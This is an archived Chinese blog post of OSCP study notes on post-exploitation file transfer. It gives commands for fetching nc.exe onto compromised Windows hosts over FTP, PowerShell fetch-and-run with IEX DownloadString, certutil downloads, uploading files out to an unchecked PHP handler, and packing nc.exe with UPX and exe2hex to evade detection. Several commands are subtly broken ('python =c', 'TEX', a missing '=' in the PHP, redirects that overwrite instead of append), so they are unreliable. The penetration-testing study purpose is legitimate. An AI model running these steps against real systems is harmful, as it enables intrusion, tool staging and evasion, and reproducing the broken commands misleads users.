---
title: OSCP学习笔记（8）——传输文件
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2023/04/oscp%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0%EF%BC%888%EF%BC%89-%E4%BC%A0%E8%BE%93%E6%96%87%E4%BB%B6
published_at: '2023-04-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- OSCP
- 渗透
summary: 传输文件一般发生在后渗透测试阶段，即已经突破边界并在目标主机上获取初始低权限账户 一般的任务有： 1. 权限提…
license: 版权归原作者所有
content_hash: sha256:ba3e60aa0c44988b2b47147a5a674e93a156adbaf0e1d02fa16693ae93cbde98
---

> **原文标题**：OSCP学习笔记（8）——传输文件
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2023/04/oscp%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0%EF%BC%888%EF%BC%89-%E4%BC%A0%E8%BE%93%E6%96%87%E4%BB%B6>
> **发布日期**：2023-04-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

传输文件一般发生在后渗透测试阶段，即已经突破边界并在目标主机上获取初始低权限账户
一般的任务有：
1. 权限提升
2. 权限维持
3. 横向渗透

### FTP

以pure-ftpd为例，安装并设置用户权限

```bash
apt install pure-ftpd
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null-s /etc ftpuser
pure-pw useradd offsec -u ftpuser -d /ftphome
#这里的offsec是ftp账号，映射到系统账号ftpuser，并设置密码
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
systemctl restart pure-ftpd
```

### 非交互SHELL升级

利用python的pty模块可以获取伪终端

```bash
python =c 'import pty; pty.spawn("/bin/bash")'
```

针对bash还有其他方法获取完整功能终端

```bash
bash
#先让自己处于bash环境
python =c 'import pty; pty.spawn("/bin/bash")'
#先创建伪终端
^Z
#Ctrl+Z置入后台
stty raw -echo
#命令将终端设置为原始模式
fg
#按ctrl+z时，进程将挂起并停止。使用 fg，您可以将挂起的作业移动到前台，使用 bg，您可以在后台运行它。
export SHELL=/bin/bash
export TERM=screen
#这是Shell环境变量
stty rows 40 columns 128
#修改shell大小
reset
#重置终端的状态
```

### Windows文件传输

Linux有curl、netcat、wget等文件，但是Windows上只默认包含FTP且无法获得交互终端
可以取巧使用文件传输指令

```bash
echo open <HOST> 21>ftp.txt
echo USER offsec>>ftp.txt
echo lab>>ftp.txt
echo bin >ftp.txt
echo GET nc.exe >ftp.txt
echo bye >ftp.txt
ftp -v-n -s:ftp.txt
```

也可以使用vbs/powershell脚本下载文件的

```powershell
powershell.exe (New-Object System.Net.WebClient).DownloadFile('<URL>','<FILE>')
#下载文件并保存
powershell.exe TEX (New-Object System.Net.WebClient).DownloadString('<URL>')
#直接运行脚本
```

其他方法

```bash
certutil.exe -urlcache -split -f "<URL>" <FILE>
#Windows自带工具，需要在管理员权限的命令提示符或 PowerShell 终端中执行
rdesktop -u <USER> a.b.c.d -p <PASSWORD> -g 1200x900 -x 0x80 -r sound:local -r disk:LinuxPictures=<DIR>
#远程桌面连接同时挂载共享文件夹、建议别折腾，直接用Windows
```

上传文件也是可以的

```bash
powershell.exe (New-Object System.Net.WebClient).UploadFile('<URL>','<FILE>')
```

对应的PHP后端

```php
<?php
    $uploaddir='/var/www/uploads/';
    $uploadfile $uploaddir.$_FILES['file']['name'];
    move_uploaded_file($_FILES['file']['tmp_name'],$uploadfile);
?>
```

### 文件混淆/绕过

压缩打包二进制文件

```bash
upx -9 nc.exe
#使用 UPX 压缩工具对 nc.exe 文件进行压缩，压缩级别为最高压缩比
exe2hex -x nc.exe -p nc.cmd
#将 nc.exe 文件转换为十六进制格式，并将结果输出到 nc.cmd 文件中
powershell nc.cmd
#在 PowerShell 终端中执行 nc.cmd 文件，这将导致 nc.exe 文件被解码并在系统中执行
```
